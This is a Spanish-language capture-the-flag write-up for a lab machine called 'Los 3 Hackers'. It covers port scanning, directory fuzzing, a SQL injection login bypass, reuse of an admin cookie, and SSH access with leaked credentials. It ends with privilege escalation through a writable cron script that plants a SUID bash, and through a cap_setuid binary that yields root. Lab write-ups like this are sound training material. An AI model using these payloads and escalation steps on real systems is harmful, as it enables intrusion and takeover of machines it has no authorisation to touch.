# Los 3 Hackers

Dificulta&#x64;**:** Fácil

***

### Reconocimiento

```bash
ping -c 1 172.17.0.2
```

```bash
sudo nmap -p- --open --min-rate 1000 -sS -n -Pn 172.17.0.2 -oG allPorts
```

Puertos abiertos:

```
22/tcp  SSH   OpenSSH 8.9p1 Ubuntu
80/tcp  HTTP  Gunicorn
```

```bash
sudo nmap -p22,80 -sCV 172.17.0.2 -oN targeted
```

La web muestra el título:

```
Los 3 Hackers – Ayuda al Red Hacker
```

***

### Explotación

#### Enumeración web

```bash
ffuf -c -u "http://172.17.0.2/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

```bash
gobuster dir -u http://172.17.0.2 \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt \
  -x php,html,txt,json,zip
```

Salida relevante:

```
wow.zip              (Status: 403) [Size: 20]
```

Se intentó SQL injection en el login:

```
admin' OR '1'='1'-- -
```

El WAF bloqueó los intentos con:

```
Patrón no permitido detectado
```

Hasta que esto funcionó:

```
admin' -- -
```

#### Cookie de administrador

Se obtuvo una cookie de sesión de administrador:

```
session=eyJyb2xlIjoiYWRtaW4iLCJ1c2VybmFtZSI6ImFkbWluIn0.arAYlA.v76RiaOcYdCZ0cfHXZnMPh5sOcw
```

Decodificada:

```json
{"role":"admin","username":"admin"}
```

#### Fuzzing con cookie de admin

```bash
ffuf -c -u "http://172.17.0.2/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt \
  -H "Cookie: session=eyJyb2xlIjoiYWRtaW4iLCJ1c2VybmFtZSI6ImFkbWluIn0.arAYlA.v76RiaOcYdCZ0cfHXZnMPh5sOcw" \
  -e .php,.py,.html,.txt,.bak,.zip,.json
```

Salida relevante:

```
wow.zip                 [Status: 200, Size: 204, Words: 1, Lines: 4, Duration: 9ms]
```

Con la cookie, `wow.zip` es accesible.

#### Descarga y extracción

```bash
wget --header="Cookie: session=eyJyb2xlIjoiYWRtaW4iLCJ1c2VybmFtZSI6ImFkbWluIn0.arAYlA.v76RiaOcYdCZ0cfHXZnMPh5sOcw" \
  http://172.17.0.2/wow.zip
```

```bash
unzip wow.zip
cat permission.txt
```

Contenido:

```
redhacker:h4ck1NNN62026!!
```

#### Acceso SSH como `redhacker`

```bash
ssh redhacker@172.17.0.2
# password: h4ck1NNN62026!!
```

***

### Escalada

#### De `redhacker` a `bluehacker`

```bash
find / -type f -user bluehacker -readable -not -path "/proc/*" 2>/dev/null
```

Resultado:

```
/srv/internal/index.html
```

```bash
cat /srv/internal/index.html
```

Credenciales encontradas:

```
bluehacker:xKpIEAE3fkp--
```

```bash
su bluehacker
# password: xKpIEAE3fkp--
```

#### De `bluehacker` a `blackhacker`

`user.txt` contiene una pista:

```
Cada minuto comprueba que todo siga exactamente como él lo dejó.
```

```bash
ps aux
```

Se observa que cada minuto se ejecuta:

```
/bin/sh -c /opt/maintenance/m.sh
```

como `blackhacker`.

```bash
find / -type f -user blackhacker -readable -not -path "/proc/*" 2>/dev/null
# /opt/maintenance/m.sh
```

El script es propiedad de `blackhacker` pero **escribible por `bluehacker`**.

Editamos `/opt/maintenance/m.sh` añadiendo:

```bash
cp /bin/bash /tmp/blackbash; chmod 4755 /tmp/blackbash
```

Esperamos al cron y ejecutamos:

```bash
/tmp/blackbash -p
```

Obtenemos `euid=blackhacker` (UID efectivo 1002). Para ser `blackhacker` al 100% (UID real = euid):

```bash
python3 -c 'import os, pty; os.setresuid(os.geteuid(), os.geteuid(), os.geteuid()); pty.spawn("/bin/bash")'
```

Ahora `whoami` y `id` muestran `blackhacker` como usuario real.

#### De `blackhacker` a `root`

Enumeramos capacidades:

```bash
getcap -r / 2>/dev/null
```

Resultado:

```
/usr/local/bin/syscheck cap_setuid=ep
```

Ejecutamos `syscheck`:

```bash
/usr/local/bin/syscheck
>>> import os
>>> os.setuid(0)
>>> os.system("/bin/bash")
```

Obtenemos shell como **root**:

```
root@751dd3d0c034:/srv# whoami
root
```
